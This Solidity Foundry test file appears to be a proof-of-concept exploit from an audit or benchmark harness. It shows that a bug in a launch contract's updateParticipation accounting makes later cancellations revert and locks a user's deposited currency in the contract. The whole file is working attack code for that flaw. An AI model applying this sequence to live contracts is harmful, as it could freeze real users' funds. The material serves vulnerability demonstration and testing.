// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_312_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        // Make currency amount != token amount (price 2x) so the accounting
        // bug in updateParticipation (currency deltas written into token map) manifests.
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId, address(currency), CurrencyConfig({tokenPriceBps: 2 * 10 ** 18, isEnabled: true})
        );

        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // --- Probe before: a fresh participate + cancel works fine ---
        bytes32 pid1 = "probe-participation-id-1";
        _participate(pid1, 600 * 10 ** 18);
        bool okBefore = _cancelProbe(pid1);
        assertTrue(okBefore, "probe before failed");

        // --- Attack: user participates again, then updates participation upward ---
        bytes32 pid2 = "attack-participation-id-2";
        bytes32 pid3 = "attack-participation-id-3";
        _participate(pid2, 600 * 10 ** 18);
        _update(pid2, pid3, 1000 * 10 ** 18); // userTokens becomes 600+800=1400 instead of 1000

        // --- Probe after: a fresh cancel of the same kind now reverts ---
        bool okAfter = _cancelProbe(pid3);
        assertFalse(okAfter, "cancel should be bricked");

        // Funds locked: user1 paid 1200 + 800 = 2000e18, all stuck in the contract
        assertEq(currency.balanceOf(user1), 0, "user should have no currency left");
        assertEq(currency.balanceOf(address(launch)), 2000 * 10 ** 18, "funds locked in launch");
    }

    function _participate(bytes32 pid, uint256 tokenAmount) internal {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _update(bytes32 prevPid, bytes32 newPid, uint256 newTokenAmount) internal {
        UpdateParticipationRequest memory r = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevPid,
            newLaunchParticipationId: newPid,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user1);
        uint256 addAmt = _getCurrencyAmount(testLaunchGroupId, address(currency), newTokenAmount)
            - _getCurrencyAmount(testLaunchGroupId, address(currency), 600 * 10 ** 18);
        currency.approve(address(launch), addAmt);
        launch.updateParticipation(r, sig);
        vm.stopPrank();
    }

    function _cancelProbe(bytes32 pid) internal returns (bool) {
        CancelParticipationRequest memory c = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(c));
        vm.startPrank(user1);
        bool ok = _probe("cancelParticipation", address(launch), abi.encodeCall(Launch.cancelParticipation, (c, sig)));
        vm.stopPrank();
        return ok;
    }
}
